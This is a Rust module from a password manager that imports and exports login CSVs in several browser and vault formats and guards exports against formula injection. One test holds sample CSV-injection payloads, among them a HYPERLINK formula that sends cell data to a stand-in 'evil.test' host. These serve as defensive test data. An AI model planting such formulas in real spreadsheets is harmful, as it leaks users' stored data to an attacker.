//! CSV import and export: Chrome, Safari, Firefox, 1Password and Bitwarden column layouts
//! (found by header name, so extra or reordered columns are fine), and the Chrome export format.

use std::borrow::Cow;
use std::path::Path;

use secrecy::{ExposeSecret, SecretString};
use zeroize::Zeroizing;

use crate::origin::Origin;
use crate::{Error, Result};

/// One row read from a CSV, before it is merged into the vault. No `Debug`: it holds secrets.
pub struct ImportRow {
    /// Normalised origin ("https://example.com").
    pub origin: String,
    pub username: String,
    pub password: SecretString,
    pub notes: String,
    /// An `otpauth://` URI or base32 secret (Safari, 1Password, Bitwarden).
    pub totp: Option<SecretString>,
}

const URL: &[&str] = &["url", "login_uri", "website", "web site", "address"];
const USER: &[&str] = &["username", "login_username", "login"];
const PASS: &[&str] = &["password", "login_password"];
const NOTE: &[&str] = &["note", "notes"];
const TOTP: &[&str] = &["otpauth", "login_totp", "totp", "one-time password"];

fn col(headers: &csv::StringRecord, names: &[&str]) -> Option<usize> {
    headers
        .iter()
        .position(|h| names.contains(&h.trim().to_lowercase().as_str()))
}

pub(crate) fn origin_of(url: &str) -> Option<String> {
    // Bitwarden may hold several URIs, one per line: use the first.
    let u = url.lines().next()?.trim();
    if u.is_empty() {
        return None;
    }
    let u = if u.contains("://") {
        u.to_owned()
    } else {
        format!("https://{u}")
    };
    Origin::parse(&u).ok().map(|o| o.to_string())
}

/// Parses an exported CSV in any supported layout. Rows with no password or an unusable URL
/// (android apps, empty) are skipped. A file with no URL and password columns is `Invalid`.
pub fn import(data: &[u8]) -> Result<Vec<ImportRow>> {
    import_counted(data).map(|(rows, _)| rows)
}

/// [`import`], and how many rows were skipped (no password or an unusable URL).
pub fn import_counted(data: &[u8]) -> Result<(Vec<ImportRow>, usize)> {
    let data = data.strip_prefix(b"\xEF\xBB\xBF").unwrap_or(data);
    let mut rdr = csv::ReaderBuilder::new()
        .flexible(true)
        .trim(csv::Trim::None)
        .from_reader(data);
    let headers = rdr
        .headers()
        .map_err(|_| Error::Invalid("not a CSV"))?
        .clone();
    let (Some(iu), Some(ip)) = (col(&headers, URL), col(&headers, PASS)) else {
        return Err(Error::Invalid("unrecognised CSV columns"));
    };
    let (iname, inote, itotp) = (
        col(&headers, USER),
        col(&headers, NOTE),
        col(&headers, TOTP),
    );
    let mut out = Vec::new();
    let mut skipped = 0;
    for rec in rdr.records() {
        let rec = rec.map_err(|_| Error::Invalid("bad CSV row"))?;
        let get = |i: Option<usize>| i.and_then(|i| rec.get(i)).unwrap_or("");
        let password = get(Some(ip));
        let Some(origin) = origin_of(get(Some(iu))).filter(|_| !password.is_empty()) else {
            skipped += 1;
            continue;
        };
        let totp = get(itotp).trim();
        out.push(ImportRow {
            origin,
            username: unguard(get(iname)).into_owned(),
            password: SecretString::from(unguard(password).into_owned()),
            notes: unguard(get(inote)).into_owned(),
            totp: (!totp.is_empty()).then(|| SecretString::from(totp.to_owned())),
        });
    }
    Ok((out, skipped))
}

const FORMULA_LEAD: &[char] = &['=', '+', '-', '@', '\t', '\r'];

/// OWASP CSV-injection guard: a cell that starts with `= + - @ TAB CR` would run as a formula
/// in Numbers/Excel, so it gets a leading single quote.
fn guard(s: &str) -> Cow<'_, str> {
    if s.starts_with(FORMULA_LEAD) {
        Cow::Owned(format!("'{s}"))
    } else {
        Cow::Borrowed(s)
    }
}

/// Undoes [`guard`] on import: a leading quote is removed only when a formula character follows.
fn unguard(s: &str) -> Cow<'_, str> {
    match s.strip_prefix('\'') {
        Some(rest) if rest.starts_with(FORMULA_LEAD) => Cow::Owned(rest.to_owned()),
        _ => Cow::Borrowed(s),
    }
}

/// Writes the logins in Chrome's format (`name,url,username,password,note`). The caller has
/// asked for Touch ID and shown the warning; the output holds every password in plain text, so
/// it is `Zeroizing` and cells that could run as formulas are quoted (see [`guard`]). A password
/// that really starts with a quote followed by a formula character does not round-trip.
pub fn export(rows: &[ImportRow]) -> Result<Zeroizing<Vec<u8>>> {
    let mut w = csv::Writer::from_writer(Vec::new());
    w.write_record(["name", "url", "username", "password", "note"])
        .map_err(|_| Error::Storage)?;
    for r in rows {
        let name = r.origin.split("://").nth(1).unwrap_or(&r.origin);
        w.write_record([
            guard(name).as_ref(),
            &r.origin,
            guard(&r.username).as_ref(),
            guard(r.password.expose_secret()).as_ref(),
            guard(&r.notes).as_ref(),
        ])
        .map_err(|_| Error::Storage)?;
    }
    Ok(Zeroizing::new(w.into_inner().map_err(|_| Error::Storage)?))
}

/// Writes an export to a NEW file `path` with owner-only (0600) permissions and fsyncs it.
/// Refuses an existing file. A failed write removes the partial file. Not done here: marking the
/// file excluded from Time Machine/Spotlight (the `com_apple_backup_excludeItem` xattr needs
/// libc, which this pure crate avoids) and refusing iCloud-synced folders; the app must warn the
/// user and tell them to delete the file.
pub fn write_export(path: &Path, data: &[u8]) -> Result<()> {
    use std::io::Write;
    let mut o = std::fs::OpenOptions::new();
    o.write(true).create_new(true);
    #[cfg(unix)]
    std::os::unix::fs::OpenOptionsExt::mode(&mut o, 0o600);
    let mut f = o.open(path).map_err(|_| Error::Storage)?;
    let r = f.write_all(data).and_then(|()| f.sync_all());
    if r.is_err() {
        drop(f);
        let _ = std::fs::remove_file(path);
        return Err(Error::Storage);
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    fn pw(r: &ImportRow) -> &str {
        r.password.expose_secret()
    }

    #[test]
    fn chrome() {
        let csv = "name,url,username,password,note\nex,https://Example.com/login,me,p1,\"two\nlines, ok\"\nbad,android://x,u,p,\nnopw,https://a.test,u,,\n";
        let r = import(csv.as_bytes()).unwrap();
        assert_eq!(r.len(), 1);
        assert_eq!(
            (r[0].origin.as_str(), r[0].username.as_str(), pw(&r[0])),
            ("https://example.com", "me", "p1")
        );
        assert_eq!(r[0].notes, "two\nlines, ok");
        assert!(r[0].totp.is_none());
    }

    #[test]
    fn safari_with_bom_and_otp() {
        let csv = "\u{feff}Title,URL,Username,Password,Notes,OTPAuth\n\"A \"\"q\"\"\",https://a.test:8443/x,u,\"p,w\",n,otpauth://totp/x?secret=GEZDGNBV\n";
        let r = import(csv.as_bytes()).unwrap();
        assert_eq!(r[0].origin, "https://a.test:8443");
        assert_eq!(pw(&r[0]), "p,w");
        assert_eq!(
            r[0].totp.as_ref().unwrap().expose_secret(),
            "otpauth://totp/x?secret=GEZDGNBV"
        );
    }

    #[test]
    fn firefox_bitwarden_1password() {
        let ff = "url,username,password,httpRealm,formActionOrigin,guid,timeCreated,timeLastUsed,timePasswordChanged\nhttps://f.test,u,p,,https://f.test,{g},1,2,3\n";
        assert_eq!(import(ff.as_bytes()).unwrap()[0].origin, "https://f.test");

        let bw = "folder,favorite,type,name,notes,fields,reprompt,login_uri,login_username,login_password,login_totp\n,0,login,B,note,,0,\"https://b.test\nhttps://b2.test\",bu,bp,JBSWY3DPEHPK3PXP\n";
        let r = import(bw.as_bytes()).unwrap();
        assert_eq!(
            (r[0].origin.as_str(), r[0].username.as_str(), pw(&r[0])),
            ("https://b.test", "bu", "bp")
        );
        assert_eq!(
            r[0].totp.as_ref().unwrap().expose_secret(),
            "JBSWY3DPEHPK3PXP"
        );

        let op = "Title,Url,Username,Password,Notes,Type\nO,o.test,ou,op,on,Login\n";
        let r = import(op.as_bytes()).unwrap();
        assert_eq!(
            (r[0].origin.as_str(), r[0].notes.as_str()),
            ("https://o.test", "on")
        );
    }

    #[test]
    fn rejects_unknown_layout_and_ragged_rows_ok() {
        assert!(import(b"a,b\n1,2\n").is_err());
        assert!(import(b"").is_err());
        let r =
            import(b"url,username,password\nhttps://a.test,u,p,extra\nhttps://b.test,u\n").unwrap();
        assert_eq!(r.len(), 1);
    }

    #[test]
    fn export_round_trips_in_chrome_format() {
        let rows = vec![ImportRow {
            origin: "https://example.com".into(),
            username: "me".into(),
            password: SecretString::from("a\"b,c".to_owned()),
            notes: "x\ny".into(),
            totp: None,
        }];
        let out = export(&rows).unwrap();
        assert!(out.starts_with(b"name,url,username,password,note\n"));
        let back = import(&out).unwrap();
        assert_eq!(
            (
                back[0].origin.as_str(),
                pw(&back[0]),
                back[0].notes.as_str()
            ),
            ("https://example.com", "a\"b,c", "x\ny")
        );
    }

    #[test]
    fn export_quotes_formulas_and_import_undoes_it() {
        let mk = |u: &str, p: &str, n: &str| ImportRow {
            origin: "https://a.test".into(),
            username: u.into(),
            password: SecretString::from(p.to_owned()),
            notes: n.into(),
            totp: None,
        };
        let evil = "=HYPERLINK(\"https://evil.test/?\"&D2,\"x\")";
        let rows = [
            mk(evil, "+cmd|x", "@SUM(A1)"),
            mk("-1", "\tt", "\rr"),
            mk("plain", "pw", "n"),
        ];
        let out = export(&rows).unwrap();
        let text = String::from_utf8(out.to_vec()).unwrap();
        for line in text.lines().skip(1) {
            for cell in line.split(',') {
                assert!(!cell.starts_with(['=', '+', '@']), "{cell}");
            }
        }
        assert!(text.contains(&format!("'{evil}").replace('"', "\"\"")));
        let back = import(&out).unwrap();
        assert_eq!(back[0].username, evil);
        assert_eq!(pw(&back[0]), "+cmd|x");
        assert_eq!(back[0].notes, "@SUM(A1)");
        assert_eq!((back[1].username.as_str(), pw(&back[1])), ("-1", "\tt"));
        assert_eq!(pw(&back[2]), "pw");
        // a quote not followed by a formula character is left alone
        assert_eq!(unguard("'hello"), "'hello");
    }

    #[test]
    fn write_export_is_new_and_private() {
        let p = std::env::temp_dir().join(format!("onyx-csv-{}.csv", uuid::Uuid::new_v4()));
        write_export(&p, b"a,b\n").unwrap();
        assert_eq!(std::fs::read(&p).unwrap(), b"a,b\n");
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            assert_eq!(
                std::fs::metadata(&p).unwrap().permissions().mode() & 0o777,
                0o600
            );
        }
        assert!(write_export(&p, b"x").is_err(), "never overwrites");
        assert_eq!(std::fs::read(&p).unwrap(), b"a,b\n");
        std::fs::remove_file(&p).unwrap();
    }
}
